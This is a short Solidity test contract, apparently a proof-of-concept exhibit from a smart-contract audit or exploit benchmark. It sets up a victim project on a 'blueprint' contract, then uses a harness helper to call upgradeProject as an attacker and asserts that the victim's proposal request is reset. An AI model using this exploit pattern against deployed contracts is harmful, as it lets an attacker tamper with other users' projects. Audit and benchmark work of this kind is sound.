// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_538_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));

        _setupVictimProject(victim, pid);

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("attackerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, bytes32 requestProposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(requestProposalAfter, bytes32(0), "victim proposal request was not reset");
    }

    function _setupVictimProject(address victim, bytes32 pid) private {
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");

        (, bytes32 requestProposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(requestProposalBefore != bytes32(0), "victim proposal setup failed");
    }
}
